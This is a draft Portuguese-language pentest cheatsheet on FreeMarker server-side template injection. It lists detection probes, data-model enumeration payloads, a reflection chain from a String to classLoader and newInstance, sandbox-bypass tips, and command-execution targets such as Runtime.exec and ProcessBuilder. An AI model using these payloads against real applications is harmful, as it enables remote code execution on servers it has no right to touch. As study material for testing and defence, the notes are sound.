---
tipo: cheatsheet
categoria: web
ferramenta_tecnologia:
tags:
  - cheatsheet
criado:
  "{ date }":
atualizado:
  "{ date }":
status: rascunho
---

# Freemake - Java


## Confirmação 
``` Confirmação
${7*7}
${"freemake"?upper_case}
${"freemake"?cap_first}
```

## O que controlo?

Se string que injeto vira tempalte controlo as diretivas `<#assign>`, `<#if>`, `<#list>`
Se string que injeto ja está dentro template existente so expressões `${aqui dentro}`
Se SSTI for cego [[SSTI - Time-Based]] ou [[SSTI - OOB]],  DNS, HTTTP, erro-based 
Se Input vai pro cache de templates ou renderiza, penso em persistencia 

## Enumeração 


Todo objeto exposto no data model é ponto de partida para reflexão.
String serve, request ou session muito bom
```
${.data_model?keys}                       variáveis disponíveis (suas "portas")
${.vars?keys}                             variáveis globais/namespaces
${.data_model["obj"]?class}               tipo de cada objeto exposto
${.data_model["obj"]?api}                 ?api permitido? (erro = bloqueado)
${.data_model["obj"].class?name}          reflexão funciona? (erro = bloqueado)
```

``` Enumerando_variaveis
<#list .data_model?keys as k> {k} </#list>
${.data_model?keys?join(", ")}
${.globals?keys?join(", ")}
${.namespace?keys?join(", ")}
${.vars?keys?join(", ")}
```

``` Enumernado_propriedades/getters
Ex: product
${product?api?keys?join(", ")}
```


## Cadeia de Exploração

Sequencia de acesso encadeados a partir de um objeto que ja alcanço, n temos acesso ao java mais conseguimos andar pelo grafo de objetos

```
você tem: String "abc"
            │ ?class            chega em java.lang.Class
            │ .protectionDomain  chega em java.security.ProtectionDomain
            │ .classLoader       chega em um ClassLoader
            │ .loadClass("X")    chega em Class X
            │ .newInstance()     chega em objeto X instanciado
            └ você virou Deus
```

## Gramatica da cadeia


| Método / Sintaxe                            | Descrição                                                  |
| :------------------------------------------ | :--------------------------------------------------------- |
| `.class` / `getClass()`                     | Obtém o tipo (classe) do objeto atual                      |
| `getMethod("x", tiposArgs).invoke(o, args)` | Chama um método pelo nome em tempo de execução (*runtime*) |
| ```getField("x").get(null) ```              | ler campo estático                                         |
| ```classloader.loadClass("Nome")```         | string -> classe (único jeito de "dizer" uma classe)       |
|                                             |                                                            |
String so vira classe apos loadclass

erro em ?new() instanciação bloqueada, troque mecanismo (use ?api / classloader)

erro em loadClass, classloader inacessível, procure outra âncora com classloader

erro em getMethod/invoke, reflexão bloqueada, tente chamada direta do método ou builtin do FreeMarker

## Alvos 


```
  freemarker.template.utility.Execute    comando direto (TemplateModel)
  java.lang.Runtime.exec                 comando via reflexão
  java.lang.ProcessBuilder.start         comando via objeto instanciado
```

